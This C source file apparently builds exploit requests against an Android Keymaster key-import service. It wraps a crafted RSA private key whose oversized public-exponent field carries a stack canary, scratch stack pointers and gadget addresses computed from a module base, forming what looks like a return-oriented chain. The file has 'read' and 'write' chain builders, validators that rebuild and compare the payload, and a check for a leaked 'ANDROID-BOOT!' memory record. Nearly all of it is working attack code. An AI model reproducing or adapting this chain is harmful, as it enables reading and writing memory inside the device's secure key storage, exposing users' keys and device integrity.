#include <string.h>

#include "km_read_chain_req.h"
#include "km_read_test_key.h"

#define CMD_IMPORT_KEY 0x10bu
#define FORMAT_PKCS8 1u
#define REQ_HDR 0x18u
#define PARAM_COUNT 4u
#define PARAM_SIZE 12u

struct der {
    uint8_t *p;
    size_t len, cap;
    int err;
};

static uint32_t rd32(const uint8_t *p)
{
    return (uint32_t)p[0] | (uint32_t)p[1] << 8 |
           (uint32_t)p[2] << 16 | (uint32_t)p[3] << 24;
}

static void put32(uint8_t *p, uint32_t v)
{
    p[0] = (uint8_t)v;
    p[1] = (uint8_t)(v >> 8);
    p[2] = (uint8_t)(v >> 16);
    p[3] = (uint8_t)(v >> 24);
}

static void put64(uint8_t *p, uint64_t v)
{
    for (unsigned i = 0; i < 8; i++) p[i] = (uint8_t)(v >> (8 * i));
}

static void put(struct der *d, const void *src, size_t n)
{
    if (d->err || n > d->cap - d->len) {
        d->err = 1;
        return;
    }
    memcpy(d->p + d->len, src, n);
    d->len += n;
}

static void put_hdr(struct der *d, uint8_t tag, size_t n)
{
    uint8_t h[4];
    size_t k = 0;

    h[k++] = tag;
    if (n < 0x80) {
        h[k++] = (uint8_t)n;
    } else if (n < 0x100) {
        h[k++] = 0x81;
        h[k++] = (uint8_t)n;
    } else if (n < 0x10000) {
        h[k++] = 0x82;
        h[k++] = (uint8_t)(n >> 8);
        h[k++] = (uint8_t)n;
    } else {
        d->err = 1;
        return;
    }
    put(d, h, k);
}

static void put_uint(struct der *d, const uint8_t *v, size_t n)
{
    while (n > 1 && v[0] == 0) {
        v++;
        n--;
    }
    int pad = (v[0] & 0x80) != 0;
    put_hdr(d, 0x02, n + (size_t)pad);
    if (pad) put(d, "\0", 1);
    put(d, v, n);
}

static void put_wrapped(struct der *d, uint8_t tag, const struct der *inner)
{
    put_hdr(d, tag, inner->len);
    put(d, inner->p, inner->len);
}

static size_t chain_build(uint8_t *req, size_t cap,
                          const struct km_chain_params *p, uint64_t entry)
{
    static const uint32_t params[PARAM_COUNT][2] = {
        { 0x10000002u, 1u },
        { 0x20000001u, 2u },
        { 0x20000005u, 0u },
        { 0x20000006u, 1u },
    };
    static const uint8_t alg_id[] = {
        0x30, 0x0d, 0x06, 0x09, 0x2a, 0x86, 0x48, 0x86,
        0xf7, 0x0d, 0x01, 0x01, 0x01, 0x05, 0x00,
    };
    uint8_t e[KM_READ_EXP_LEN] = {0};
    uint8_t rsa_body[512], rsa[516], pk_body[528];
    uint64_t csp, scratch;

    if (!req || !p || cap < KM_READ_REQ_LEN || !p->base || !p->fp) return 0;
    csp = p->fp - 0x140ULL;
    scratch = csp - 0x100ULL;
    memset(req, 0, KM_READ_REQ_LEN);
    put64(e + 0x00, p->base + 0x8c04);
    put64(e + 0x18, scratch);
    put64(e + 0x30, scratch);
    put64(e + 0x40, entry);
    put64(e + 0x50, p->canary);
    put64(e + 0x80, p->base + 0x1cc34);
    put64(e + 0x98, 0x00000000ffffffd4ULL);
    put64(e + 0xb0, p->base + 0x1080);
    if (e[0] != 0x04 || e[0] & 0x80) return 0;

    struct der rb = { rsa_body, 0, sizeof rsa_body, 0 };
    put(&rb, "\x02\x01\x00", 3);
    put_uint(&rb, key_n, sizeof key_n);
    put_hdr(&rb, 0x02, sizeof e);
    put(&rb, e, sizeof e);
    put_uint(&rb, key_d, sizeof key_d);
    put_uint(&rb, key_p, sizeof key_p);
    put_uint(&rb, key_q, sizeof key_q);
    put_uint(&rb, key_dp, sizeof key_dp);
    put_uint(&rb, key_dq, sizeof key_dq);
    put_uint(&rb, key_qinv, sizeof key_qinv);

    struct der r = { rsa, 0, sizeof rsa, 0 };
    put_wrapped(&r, 0x30, &rb);
    struct der pb = { pk_body, 0, sizeof pk_body, 0 };
    put(&pb, "\x02\x01\x00", 3);
    put(&pb, alg_id, sizeof alg_id);
    put_wrapped(&pb, 0x04, &r);
    struct der out = { req + KM_READ_KEYDATA_OFF, 0,
                       KM_READ_REQ_LEN - KM_READ_KEYDATA_OFF, 0 };
    put_wrapped(&out, 0x30, &pb);
    if (rb.err || r.err || pb.err || out.err) return 0;

    put32(req + 0x00, CMD_IMPORT_KEY);
    put32(req + 0x04, FORMAT_PKCS8);
    put32(req + 0x08, REQ_HDR);
    put32(req + 0x0c, PARAM_COUNT);
    put32(req + 0x10, KM_READ_KEYDATA_OFF);
    put32(req + 0x14, (uint32_t)out.len);
    for (unsigned i = 0; i < PARAM_COUNT; i++) {
        uint8_t *pp = req + REQ_HDR + i * PARAM_SIZE;
        put32(pp, params[i][0]);
        put32(pp + 4, params[i][1]);
    }
    if (KM_READ_EXP_OFF + KM_READ_EXP_LEN > KM_READ_KEYDATA_OFF + out.len ||
        KM_READ_PATCH_OFF + 8 > KM_READ_EXP_OFF + KM_READ_EXP_LEN) return 0;
    return KM_READ_REQ_LEN;
}

size_t km_read_chain_build(uint8_t *req, size_t cap,
                           const struct km_chain_params *p)
{
    if (!p) return 0;
    return chain_build(req, cap, p, p->base + 0xb5d8);
}

size_t km_write_chain_build(uint8_t *req, size_t cap,
                            const struct km_chain_params *p)
{
    if (!p) return 0;
    return chain_build(req, cap, p, p->base + KM_WRITE_ENTRY_OFF);
}

static int der_take(const uint8_t **p, size_t *left, uint8_t want,
                    const uint8_t **value, size_t *value_len)
{
    size_t n;
    if (*left < 2 || (*p)[0] != want) return 0;
    n = (*p)[1];
    *p += 2;
    *left -= 2;
    if (n & 0x80) {
        unsigned k = n & 0x7f;
        if ((k != 1 && k != 2) || *left < k) return 0;
        n = 0;
        for (unsigned i = 0; i < k; i++) n = (n << 8) | (*p)[i];
        *p += k;
        *left -= k;
    }
    if (n > *left) return 0;
    *value = *p;
    *value_len = n;
    *p += n;
    *left -= n;
    return 1;
}

size_t km_read_chain_find_exponent(const uint8_t *req, size_t len)
{
    const uint8_t *p, *v;
    size_t left, n;

    if (!req || len != KM_READ_REQ_LEN || rd32(req) != CMD_IMPORT_KEY ||
        rd32(req + 4) != FORMAT_PKCS8 || rd32(req + 8) != REQ_HDR ||
        rd32(req + 12) != PARAM_COUNT || rd32(req + 16) != KM_READ_KEYDATA_OFF ||
        rd32(req + 20) == 0 || rd32(req + 20) > len - KM_READ_KEYDATA_OFF) return 0;
    p = req + KM_READ_KEYDATA_OFF;
    left = rd32(req + 20);
    if (!der_take(&p, &left, 0x30, &v, &n)) return 0;
    p = v;
    left = n;
    if (!der_take(&p, &left, 0x02, &v, &n) ||
        !der_take(&p, &left, 0x30, &v, &n) ||
        !der_take(&p, &left, 0x04, &v, &n)) return 0;
    p = v;
    left = n;
    if (!der_take(&p, &left, 0x30, &v, &n)) return 0;
    p = v;
    left = n;
    if (!der_take(&p, &left, 0x02, &v, &n) ||
        !der_take(&p, &left, 0x02, &v, &n) ||
        !der_take(&p, &left, 0x02, &v, &n)) return 0;
    if (n != KM_READ_EXP_LEN || v[0] != 0x04) return 0;
    return (size_t)(v - req);
}

int km_read_chain_validate(const uint8_t *req, size_t len,
                           const struct km_chain_params *p)
{
    uint8_t rebuilt[KM_READ_REQ_LEN];
    if (!p || km_read_chain_find_exponent(req, len) != KM_READ_EXP_OFF) return 0;
    if (km_read_chain_build(rebuilt, sizeof rebuilt, p) != len) return 0;
    return !memcmp(req, rebuilt, len);
}

int km_write_chain_validate(const uint8_t *req, size_t len,
                            const struct km_chain_params *p)
{
    uint8_t rebuilt[KM_READ_REQ_LEN];
    if (!p || km_read_chain_find_exponent(req, len) != KM_READ_EXP_OFF) return 0;
    if (km_write_chain_build(rebuilt, sizeof rebuilt, p) != len) return 0;
    return !memcmp(req, rebuilt, len);
}

int km_read_chain_record_valid(const uint8_t *buf, size_t len)
{
    static const char magic[] = "ANDROID-BOOT!";
    size_t i = 0;
    if (!buf || len != KM_READ_BUF_LEN || memcmp(buf, magic, sizeof magic - 1)) return 0;
    while (i < len && buf[i] == KM_READ_SENTINEL) i++;
    return i != len;
}
